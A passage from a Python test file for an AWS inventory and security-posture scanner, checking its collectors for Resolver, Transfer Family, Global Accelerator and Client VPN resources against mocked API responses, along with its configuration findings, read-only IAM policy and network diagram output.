              ListResolverRuleAssociations={"ResolverRuleAssociations": [
                  {"ResolverRuleId": "rslvr-rr-1", "VPCId": "vpc-2"}, {"ResolverRuleId": "rslvr-rr-1", "VPCId": "vpc-1"},
                  {"ResolverRuleId": "rslvr-autodefined-rr-internet-resolver", "VPCId": "vpc-1"}]})
    res = run_scan(AwsContext(), select(["resolver_endpoints", "resolver_rules"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    inb, out = res.rows["resolver_endpoints"]
    assert (inb["Direction"], inb["Subnets"], inb["IpAddresses"], inb["_vpc"]) == ("INBOUND", "subnet-a, subnet-b", "10.0.1.5, 10.0.2.5", "vpc-1")
    assert out["_subnets"] == ["subnet-a"]
    (rule,) = res.rows["resolver_rules"]                  # the SYSTEM rule is not listed
    assert (rule["DomainName"], rule["TargetIps"], rule["AssociatedVpcCount"], rule["AssociatedVpcs"]) == (
        "corp.example.com.", "10.9.9.9:53", 2, "vpc-1, vpc-2")
    monkeypatch.setitem(AWS_FAKES, "ListResolverRuleAssociations", lambda p: (_ for _ in ()).throw(_clienterr("AccessDeniedException", "no")))
    res = run_scan(AwsContext(), select(["resolver_rules"]), [REGION], quiet=True)
    assert res.rows["resolver_rules"][0]["AssociatedVpcs"] == "<not readable>" and res.errors[0]["Severity"] == "partial"


@mock_aws
def test_transfer_collector_rows(monkeypatch):
    srv = {"Arn": "arn:aws:transfer:us-east-1:123456789012:server/s-1", "ServerId": "s-1", "State": "ONLINE", "EndpointType": "VPC",
           "Domain": "S3", "IdentityProviderType": "AWS_LAMBDA", "UserCount": 3}
    _fake_all(monkeypatch, ListServers={"Servers": [srv, dict(srv, ServerId="s-2", Arn=srv["Arn"] + "2")]},
              DescribeServer=lambda p: {"Server": dict(
                  srv, ServerId=p["ServerId"], Protocols=["SFTP", "FTP"], SecurityPolicyName="TransferSecurityPolicy-2024-01",
                  EndpointDetails={"VpcId": "vpc-1", "SubnetIds": ["subnet-a"], "SecurityGroupIds": ["sg-1"]},
                  Tags=[{"Key": "Name", "Value": "files"}], LoggingRole="arn:aws:iam::123456789012:role/log")}
              if p["ServerId"] == "s-1" else (_ for _ in ()).throw(_clienterr("AccessDeniedException", "no")))
    res = run_scan(AwsContext(), select(["transfer_servers"]), [REGION], quiet=True)
    a, b = res.rows["transfer_servers"]
    assert (a["Name"], a["Protocols"], a["VpcId"], a["Logging"], a["UserCount"], a["_protocols"]) == (
        "files", "SFTP, FTP", "vpc-1", True, 3, ["SFTP", "FTP"])
    assert a["_subnets"] == ["subnet-a"] and a["SecurityPolicy"].endswith("2024-01")
    assert (b["Protocols"], b["_known"], b["UserCount"]) == ("<not readable>", False, 3)    # listed fields only
    assert [e["Severity"] for e in res.errors] == ["partial"]


@mock_aws
def test_global_accelerator_collector_rows_and_govcloud_skip(monkeypatch):
    arn = "arn:aws:globalaccelerator::123456789012:accelerator/a1"
    _fake_all(monkeypatch,
              ListAccelerators={"Accelerators": [{"AcceleratorArn": arn, "Name": "web", "Status": "DEPLOYED", "Enabled": True,
                                                  "IpAddressType": "IPV4", "DnsName": "a1.awsglobalaccelerator.com",
                                                  "IpSets": [{"IpAddresses": ["192.0.2.1", "198.51.100.2"]}]}]},
              DescribeAcceleratorAttributes={"AcceleratorAttributes": {"FlowLogsEnabled": False}},
              ListListeners={"Listeners": [{"ListenerArn": arn + "/listener/l1", "Protocol": "TCP",
                                            "PortRanges": [{"FromPort": 80, "ToPort": 80}, {"FromPort": 8000, "ToPort": 8100}]}]},
              ListEndpointGroups={"EndpointGroups": [{"EndpointGroupRegion": "eu-west-1"}, {"EndpointGroupRegion": "us-east-1"}]})
    res = run_scan(AwsContext(), select(["global_accelerators"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    (r,) = res.rows["global_accelerators"]
    assert r["Region"] == "global" and COLLECTORS["global_accelerators"].is_global
    assert (r["StaticIps"], r["FlowLogs"], r["Listeners"], r["Ports"], r["EndpointRegions"]) == (
        "192.0.2.1, 198.51.100.2", False, 1, "TCP 80,8000-8100", "eu-west-1, us-east-1")
    from cloudsitrep.collectors.netextras import global_accelerators
    gov = _CostCtx("aws-us-gov")
    assert global_accelerators(gov) == [] and all(p["Severity"] == "info" for p in gov.problems) and not gov.clients


def test_global_accelerator_client_is_pinned_to_us_west_2():
    from cloudsitrep.collectors import netextras
    seen = []

    class Ctx(_CostCtx):
        def client(self, service, region=None):
            seen.append((service, region))
            return boto3.client(service, region_name=region or REGION)
    with mock_aws():
        netextras.global_accelerators(Ctx())
    assert seen and set(seen) == {("globalaccelerator", "us-west-2")}


def test_network_extra_collectors_registered_with_policy_actions_and_sheet_notes():
    from cloudsitrep.sections import SHEET_NOTES, section_of
    load_all()
    want = {"client_vpn_endpoints": "Network", "resolver_endpoints": "Network", "resolver_rules": "Network",
            "global_accelerators": "Network", "transfer_servers": "Storage & backup"}
    policy = json.dumps(iam_policy(["all"]))
    for key, section in want.items():
        c = COLLECTORS[key]
        assert (c.group, section_of(key)) == ("ops", section) and key in SHEET_NOTES, key
        assert c.actions and all(a in policy for a in c.actions), key
        assert all(a.split(":")[1].startswith(("Describe", "List", "Get")) for a in c.actions)
    assert [k for k, c in COLLECTORS.items() if c.is_global and k in want] == ["global_accelerators"]
    assert "globalaccelerator:DescribeAcceleratorAttributes" in policy and "transfer:DescribeServer" in policy


def test_network_extra_ops_checks_positive_and_negative():
    res = _synthetic({
        "client_vpn_endpoints": [
            {"ClientVpnEndpointId": "cvpn-1", "Name": "staff", "Status": "available", "ConnectionLogging": False},
            {"ClientVpnEndpointId": "cvpn-2", "Status": "available", "ConnectionLogging": True},
            {"ClientVpnEndpointId": "cvpn-3", "Status": "deleting", "ConnectionLogging": False}],
        "resolver_endpoints": [
            {"ResolverEndpointId": "rslvr-1", "Direction": "INBOUND", "Status": "OPERATIONAL", "IpAddressCount": 1},
            {"ResolverEndpointId": "rslvr-2", "Direction": "OUTBOUND", "Status": "OPERATIONAL", "IpAddressCount": 2},
            {"ResolverEndpointId": "rslvr-3", "Direction": "OUTBOUND", "Status": "DELETING", "IpAddressCount": 1}],
        "transfer_servers": [
            {"ServerId": "s-ftp", "_known": True, "State": "ONLINE", "_protocols": ["SFTP", "FTP"], "EndpointType": "VPC", "Logging": True},
            {"ServerId": "s-pub", "_known": True, "State": "ONLINE", "_protocols": ["SFTP"], "EndpointType": "PUBLIC", "Logging": False},
            {"ServerId": "s-ok", "_known": True, "State": "ONLINE", "_protocols": ["SFTP"], "EndpointType": "VPC", "Logging": True},
            {"ServerId": "s-off", "_known": True, "State": "OFFLINE", "_protocols": ["FTP"], "EndpointType": "PUBLIC", "Logging": False},
            {"ServerId": "s-unread", "_known": False, "State": "ONLINE", "_protocols": [], "EndpointType": "PUBLIC", "Logging": False}],
        "global_accelerators": [
            {"Name": "nolog", "Type": "Standard", "FlowLogs": False, "Region": "global"},
            {"Name": "log", "Type": "Standard", "FlowLogs": True, "Region": "global"},
            {"Name": "unread", "Type": "Standard", "FlowLogs": "", "Region": "global"}]})
    found, by = _findings(res)
    hits = lambda check: {f.resource: f for f in found if f.check == check}   # noqa: E731

    cv = hits("Client VPN endpoint without connection logging")
    assert set(cv) == {"cvpn-1"} and cv["cvpn-1"].severity == "Medium" and "modify-client-vpn-endpoint" in cv["cvpn-1"].fix
    assert by["Client VPN endpoint without connection logging"].checked == 2
    rs = hits("Route 53 Resolver endpoint with fewer than 2 IP addresses")
    assert set(rs) == {"rslvr-1"} and rs["rslvr-1"].severity == "Medium" and by["Route 53 Resolver endpoint with fewer than 2 IP addresses"].checked == 2
    ftp = hits("Transfer Family server using plaintext FTP")
    assert set(ftp) == {"s-ftp"} and ftp["s-ftp"].severity == "High"
    pub = hits("Transfer Family server with a public endpoint")
    assert set(pub) == {"s-pub"} and pub["s-pub"].severity == "Low"
    log = hits("Transfer Family server without logging")
    assert set(log) == {"s-pub"} and log["s-pub"].severity == "Low"
    assert by["Transfer Family server using plaintext FTP"].checked == 3          # offline and unreadable servers are not judged
    ga = hits("Global Accelerator flow logs disabled")
    assert set(ga) == {"nolog"} and ga["nolog"].severity == "Low" and by["Global Accelerator flow logs disabled"].checked == 2
    assert all(f.action for f in found)


@mock_aws
def test_client_vpn_and_resolver_endpoints_are_drawn_in_their_subnets(monkeypatch):
    from cloudsitrep.netdiagram import Box, build, to_svg
    ids = _network_seed()
    _fake_all(monkeypatch,
              DescribeClientVpnEndpoints={"ClientVpnEndpoints": [{
                  "ClientVpnEndpointId": "cvpn-endpoint-1", "Status": {"Code": "available"}, "VpcId": ids["vpc"], "ClientCidrBlock": "10.99.0.0/22"}]},
              DescribeClientVpnTargetNetworks={"ClientVpnTargetNetworks": [
                  {"TargetNetworkId": ids["priv"], "Status": {"Code": "associated"}}]},
              ListResolverEndpoints={"ResolverEndpoints": [{
                  "Id": "rslvr-in-1", "Direction": "INBOUND", "Status": "OPERATIONAL", "HostVPCId": ids["vpc"], "IpAddressCount": 1}]},
              ListResolverEndpointIpAddresses={"IpAddresses": [{"SubnetId": ids["pub"], "Ip": "10.20.1.9"}]})
    res = run_scan(AwsContext(), select(["vpcs", "subnets", "route_tables", "internet_gateways", "vpc_peering", "nat_gateways",
                                         "ec2_instances", "client_vpn_endpoints", "resolver_endpoints"]), [REGION], quiet=True)
    assert not [e for e in res.errors if e["Severity"] == "error"], res.errors
    (d,) = build(res)
    labels = [b.label for b in d.shapes if isinstance(b, Box) and b.kind == "endpoint"]
    assert "Client VPN cvpn-endpoint-1" in labels and "Resolver inbound rslvr-in-1" in labels
    svg = to_svg(d)
    assert "Client VPN cvpn-endpoint-1" in svg and "sitrep" not in svg.lower()


@mock_aws
def test_elasticache_update_actions_filtered_locally(monkeypatch):
    """Real AWS rejects UpdateActionStatus without ServiceUpdateName (InvalidParameterCombination), so the
    request sends only ServiceUpdateStatus and the open statuses are kept here."""
    seen = []

    def update_actions(p):
        seen.append(p)
        if "UpdateActionStatus" in p and "ServiceUpdateName" not in p:
            from botocore.exceptions import ClientError
            raise ClientError({"Error": {"Code": "InvalidParameterCombination",
                                         "Message": "Update action status needs to be provided together with service update name."}},
                              "DescribeUpdateActions")
        return {"UpdateActions": [
            {"ReplicationGroupId": "rg-open", "ServiceUpdateName": "u1", "UpdateActionStatus": "not-applied",
             "ServiceUpdateType": "security-update", "Engine": "redis", "ServiceUpdateSeverity": "important"},
            {"ReplicationGroupId": "rg-done", "ServiceUpdateName": "u2", "UpdateActionStatus": "complete",
             "ServiceUpdateType": "security-update", "Engine": "redis"}]}
    monkeypatch.setitem(AWS_FAKES, "DescribeUpdateActions", update_actions)
    res = run_scan(AwsContext(), select(["pending_maintenance"]), [REGION], quiet=True)
    assert seen and all("UpdateActionStatus" not in p for p in seen)
    assert seen[0].get("ServiceUpdateStatus") == ["available"]
    assert [r["Resource"] for r in res.rows["pending_maintenance"] if r["Service"] == "ElastiCache"] == ["rg-open"]
    assert not [e for e in res.errors if e.get("Collector") == "pending_maintenance"]


@mock_aws
def test_quick_setup_noop_target_association_targets_no_instances(monkeypatch):
    """A Quick Setup patch policy's remediation association targets only the aws:NoOpAutomationTag placeholder
    (it runs an Automation runbook). It must not make every instance's patch coverage Unknown (real account)."""
    from cloudsitrep.schedule import coverage_rows
    seed()
    monkeypatch.setitem(AWS_FAKES, "ListAssociations", {"Associations": [
        {"Name": "AWSQuickSetup-PatchPolicy-Remediation-abc12", "AssociationId": "a-noop",
         "AssociationName": "AWS-QuickSetup-PatchPolicy-BaselineRemediation-abc12", "ScheduleExpression": "cron(0 0/1 * * ? *)",
         "Targets": [{"Key": "aws:NoOpAutomationTag", "Values": ["AWS-NoOpAutomationTarget-Value"]}]},
        {"Name": "AWS-RunPatchBaselineAssociation", "AssociationId": "a-scan", "AssociationName": "ScanForPatches",
         "ScheduleExpression": "rate(1 day)", "Targets": [{"Key": "InstanceIds", "Values": ["*"]}]}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeAssociation", lambda p: {"AssociationDescription": {
        "AssociationId": p["AssociationId"],
        "Parameters": {} if p["AssociationId"] == "a-noop" else {"Operation": ["Scan"]}}})
    res = run_scan(AwsContext(), select(["ec2_instances", "patch_schedules"]), [REGION], quiet=True)
    noop = next(r for r in res.rows["patch_schedules"] if r["Id"] == "a-noop")
    assert noop["Operation"] == "Automation (targets no instances)"
    cov = {r["Coverage"] for r in coverage_rows(res)}
    assert cov == {"Scan only"}
